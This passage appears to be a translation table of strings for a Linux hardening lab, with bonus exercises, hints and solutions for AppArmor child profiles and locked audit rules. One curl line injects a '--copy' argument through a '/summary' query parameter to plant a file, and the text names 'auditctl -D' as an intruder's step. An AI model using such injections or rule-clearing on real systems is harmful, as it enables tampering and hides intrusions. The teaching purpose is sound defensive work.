    "Bonus: a profile for the helper": "Bonus : un profil pour le programme auxiliaire",
    """
After part 2. On `confine`, the helper program has an option that the service never uses, `--copy`. Through the flaw of `/summary`, an attacker can
use it to write in the notes, since the helper has all the rights of the service:

```
curl 'http://127.0.0.1:{port}/summary?of={document}%20--copy%20{notes}/planted'
```

Give the helper a profile **of its own**, which can read the documents and write nothing. The service keeps all its functions, notes included.
""": """
Après la partie 2. Sur `confine`, le programme auxiliaire a une option que le service n'utilise jamais, `--copy`. Par la faille de
`/summary`, un attaquant peut s'en servir pour écrire dans les notes, puisque le programme auxiliaire a tous les droits du service :

```
curl 'http://127.0.0.1:{port}/summary?of={document}%20--copy%20{notes}/planted'
```

Donnez au programme auxiliaire **son propre** profil, qui peut lire les documents et ne rien écrire. Le service garde toutes ses
fonctions, notes comprises.
""",
    """
**Hint 1.** Section @@ref:apparmor@@: which letter, in place of `ix`, starts a program under another profile? This profile may be in
the same file.
""": """
**Indice 1.** Section @@ref:apparmor@@ : quelle lettre, à la place d'`ix`, lance un programme sous un autre profil ? Ce profil peut
être dans le même fichier.
""",
    """
**Hint 2.** `Cx -> helper` in the rule of the helper, and a block `profile helper {{ ... }}` inside the braces of the profile. The
child has nothing of its parent: it needs its own abstraction, its script, its shell, its tools and the documents. A `Segmentation
fault`? The child begins with its shell, which it must be able to read. The shell of the service itself still needs its `ix`.
""": """
**Indice 2.** `Cx -> helper` dans la règle du programme auxiliaire, et un bloc `profile helper {{ ... }}` à l'intérieur des accolades
du profil. L'enfant n'a rien de son parent : il lui faut sa propre abstraction, son script, son shell, ses outils et les documents.
Une `Segmentation fault` ? L'enfant commence par son shell, qu'il doit pouvoir lire. Le shell du service lui-même a toujours besoin
de son `ix`.
""",
    """
**Hint 3.** In place of the rule of the helper:

```
  {helper} Cx -> helper,

  profile helper {{
    include <abstractions/base>
    {helper} r,
    /usr/bin/dash rix,
    {documents}/** r,
  }}
```

The tools of the helper are left to you: move their rules here.
""": """
**Indice 3.** À la place de la règle du programme auxiliaire :

```
  {helper} Cx -> helper,

  profile helper {{
    include <abstractions/base>
    {helper} r,
    /usr/bin/dash rix,
    {documents}/** r,
  }}
```

Les outils du programme auxiliaire restent à votre charge : déplacez leurs règles ici.
""",
    """
**Solution.** `{file}`:

```
{profile}
```

Then `apparmor_parser -r {file}` and `systemctl restart {name}`.
""": """
**Solution.** `{file}` :

```
{profile}
```

Puis `apparmor_parser -r {file}` et `systemctl restart {name}`.
""",
    "the helper still makes its summaries, and can no longer write": "le programme auxiliaire fait toujours ses résumés, et ne peut plus écrire",
    "Bonus - Rules that root cannot change": "Bonus - Des règles que root ne peut pas changer",
    "Bonus: rules that root cannot change": "Bonus : des règles que root ne peut pas changer",
    """
After the first question of part 1. On `audit`, an intruder who becomes root begins with `auditctl -D`. Lock the rules in the kernel: nobody can change them
any more **until the next boot**, which loads and locks them again.

Do it last: a rule with a mistake is then repaired in its file, and with a `reboot`.
""": """
Après la première question de la partie 1. Sur `audit`, un intrus qui devient root commence par `auditctl -D`. Verrouillez les règles
dans le noyau : plus personne ne peut les changer **jusqu'au prochain démarrage**, qui les charge et les verrouille de nouveau.

Faites-le en dernier : une règle qui contient une erreur se répare ensuite dans son fichier, et avec un `reboot`.
""",
    """
**Hint 1.** It is one more line, in a file of `/etc/audit/rules.d`. Look for *lock* in `auditctl(8)`.
""": """
**Indice 1.** C'est une ligne de plus, dans un fichier de `/etc/audit/rules.d`. Cherchez *lock* dans `auditctl(8)`.
""",
    """
**Hint 2.** What would be loaded after this line is refused. `augenrules` puts it at the end by itself, whatever the file it is in; if you
load the rules another way, it must be the last one.
""": """
**Indice 2.** Ce qui serait chargé après cette ligne est refusé. `augenrules` la met de lui-même à la fin, quel que soit le fichier où
elle se trouve ; si vous chargez les règles autrement, elle doit être la dernière.
""",
    """
**Hint 3.** The line is `-e 2`; load the files again with `augenrules --load`. `auditctl -s` then shows `enabled 2`, and `auditctl -D` is refused.
""": """
**Indice 3.** La ligne est `-e 2` ; rechargez les fichiers avec `augenrules --load`. `auditctl -s` montre alors `enabled 2`, et
`auditctl -D` est refusé.
""",
    """
**Solution.**

```
echo '-e 2' > {file}
augenrules --load
```
""": """
**Solution.** Sur `audit`, en tant que root :

```
echo '-e 2' > {file}
augenrules --load
```
""",
    "the three rules are locked, now and after a boot": "les trois règles sont verrouillées, maintenant et après un démarrage",
    "the service listens on its port, still in its cage": "le service écoute sur son port, toujours dans sa cage",
    "the notes work, still in its cage": "les notes fonctionnent, toujours dans sa cage",
    "the summaries work, still in its cage": "les résumés fonctionnent, toujours dans sa cage",
    "the documents of the directories below are sent, still in its cage": "les documents des sous-répertoires sont envoyés, toujours dans sa cage",
    "the page is sent, still in its cage": "la page est envoyée, toujours dans sa cage",
}}
